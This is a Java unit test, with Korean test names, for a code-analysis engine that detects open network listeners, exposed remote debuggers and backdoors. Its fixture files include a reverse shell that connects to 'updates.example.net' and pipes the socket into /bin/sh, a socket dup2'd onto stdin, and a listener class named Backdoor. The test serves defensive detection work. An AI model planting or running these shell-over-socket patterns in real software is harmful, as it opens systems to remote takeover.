package com.codeagent.core.network;

import com.codeagent.core.CodeGraphEngine;
import com.codeagent.core.model.CodeNodeKind;
import org.junit.jupiter.api.BeforeAll;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.io.IOException;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.List;

import static org.assertj.core.api.Assertions.assertThat;

class NetworkScannerTest {

    @TempDir
    static Path root;

    @BeforeAll
    static void write() throws IOException {
        write("src/ops.js", """
                const net = require('net');
                const inspector = require('inspector');
                // net.createServer() 는 주석이라 보지 않는다
                const admin = net.createServer((socket) => socket.pipe(socket));
                admin.listen(4444, '0.0.0.0');
                if (process.env.DEBUG_REMOTE) inspector.open(9229, '0.0.0.0');
                """);
        write("src/app.js", """
                const express = require('express');
                const http = require('http');
                const app = express();
                http.createServer(app).listen(3000);
                """);
        write("src/update.js", """
                const net = require('net');
                const { spawn } = require('child_process');
                const client = new net.Socket();
                client.connect(8443, 'updates.example.net', () => {
                  const sh = spawn('/bin/sh', []);
                  client.pipe(sh.stdin);
                });
                """);
        write("tools/agent.py", """
                import socket, subprocess, os
                s = socket.socket()
                s.bind(("0.0.0.0", 7000))
                os.dup2(s.fileno(), 0)
                """);
        write("cmd/main.go", """
                package main

                import (
                    "net"
                    _ "net/http/pprof"
                )

                func main() { l, _ := net.Listen("tcp", ":9000"); _ = l }
                """);
        write("Backdoor.java", """
                class Backdoor { void run() throws Exception { new java.net.ServerSocket(31337); } }
                """);
        write("package.json", """
                { "scripts": { "start": "node --inspect=0.0.0.0:9229 server.js" } }
                """);
        write("test/net.test.js", """
                const net = require('net'); net.createServer();
                """);
    }

    @Test
    void 웹_프레임워크_밖에서_여는_포트와_원격_디버거를_찾는다() {
        assertThat(sinks()).contains(
                "src/ops.js:4 LISTENER net.createServer",
                "src/ops.js:6 LISTENER inspector.open",
                "tools/agent.py:3 LISTENER socket.bind",
                "cmd/main.go:5 LISTENER net/http/pprof",
                "cmd/main.go:8 LISTENER net.Listen",
                "Backdoor.java:1 LISTENER ServerSocket",
                "package.json:1 LISTENER --inspect");
    }

    @Test
    void 밖으로_잇는_소켓에_셸을_붙이면_뒷문_후보다() {
        assertThat(sinks()).contains("src/update.js:5 BACKDOOR socket + shell", "tools/agent.py:4 BACKDOOR os.dup2");
    }

    @Test
    void HTTP_서버와_주석_테스트_파일은_보지_않는다() {
        assertThat(sinks()).noneMatch(s -> s.startsWith("src/app.js") || s.startsWith("test/") || s.startsWith("src/ops.js:3"));
    }

    private static List<String> sinks() {
        return CodeGraphEngine.analyze(root).draft().nodes().stream()
                .filter(n -> n.kind() == CodeNodeKind.SINK && Boolean.TRUE.equals(n.props().get("network")))
                .map(n -> n.filePath() + ":" + n.startLine() + " " + n.props().get("category") + " " + n.props().get("api"))
                .toList();
    }

    private static void write(String path, String text) throws IOException {
        Path file = root.resolve(path);
        Files.createDirectories(file.getParent());
        Files.writeString(file, text);
    }
}
